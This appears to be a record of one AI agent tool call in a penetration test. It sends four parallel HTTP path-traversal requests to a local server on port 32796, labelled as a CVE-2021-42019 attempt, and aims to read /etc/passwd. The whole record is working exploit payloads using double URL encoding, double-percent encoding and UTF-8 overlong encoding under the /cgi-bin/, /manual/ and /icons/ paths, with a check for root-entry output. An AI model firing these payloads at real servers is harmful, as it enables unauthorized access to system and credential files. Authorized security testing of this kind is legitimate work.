# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 4种编码变体并行发送，任一返回200即确认穿越可用

## Params

```json
{"@action":"tool_compose","human_readable_thought":"4种编码变体并行发送，任一返回200即确认穿越可用","identifier":"cve_42019_multi_payload_parallel","tool_compose_payload":"[{\"call_id\":\"cgi_bin_double_encoding\",\"tool_name\":\"do_http_request\",\"call_intent\":\"向 /cgi-bin/ 前缀发送 CVE-2021-42019 双编码路径穿越请求读取 /etc/passwd\",\"depends_on\":[],\"params\":{\"https\":\"no\",\"timeout\":10,\"redirect-times\":0,\"show-request\":\"yes\",\"keyword\":\"root:x:0:0\",\"packet\":\"GET /cgi-bin/.%252e/%252e%252e/%252e%252e/%252e%252e/etc/passwd HTTP/1.1\\r\\nHost: 127.0.0.1:32796\\r\\nUser-Agent: Mozilla/5.0\\r\\nAccept: */*\\r\\n\\r\\n\"}},{\"call_id\":\"manual_double_encoding\",\"tool_name\":\"do_http_request\",\"call_intent\":\"向 /manual/ 前缀发送 CVE-2021-42019 双编码路径穿越请求读取 /etc/passwd\",\"depends_on\":[],\"params\":{\"https\":\"no\",\"timeout\":10,\"redirect-times\":0,\"show-request\":\"yes\",\"keyword\":\"root:x:0:0\",\"packet\":\"GET /manual/.%252e/%252e%252e/%252e%252e/%252e%252e/etc/passwd HTTP/1.1\\r\\nHost: 127.0.0.1:32796\\r\\nUser-Agent: Mozilla/5.0\\r\\nAccept: */*\\r\\n\\r\\n\"}},{\"call_id\":\"icons_double_percent\",\"tool_name\":\"do_http_request\",\"call_intent\":\"向 /icons/ 前缀发送双重百分号编码变体 %%32%65 读取 /etc/passwd\",\"depends_on\":[],\"params\":{\"https\":\"no\",\"timeout\":10,\"redirect-times\":0,\"show-request\":\"yes\",\"keyword\":\"root:x:0:0\",\"packet\":\"GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1\\r\\nHost: 127.0.0.1:32796\\r\\nUser-Agent: Mozilla/5.0\\r\\nAccept: */*\\r\\n\\r\\n\"}},{\"call_id\":\"icons_utf8_overlong\",\"tool_name\":\"do_http_request\",\"call_intent\":\"向 /icons/ 前缀发送 UTF-8 overlong 编码 %c0%ae 读取 /etc/passwd\",\"depends_on\":[],\"params\":{\"https\":\"no\",\"timeout\":10,\"redirect-times\":0,\"show-request\":\"yes\",\"keyword\":\"root:x:0:0\",\"packet\":\"GET /icons/.%c0%ae/.%c0%ae/.%c0%ae/.%c0%ae/etc/passwd HTTP/1.1\\r\\nHost: 127.0.0.1:32796\\r\\nUser-Agent: Mozilla/5.0\\r\\nAccept: */*\\r\\n\\r\\n\"}}]"}
```

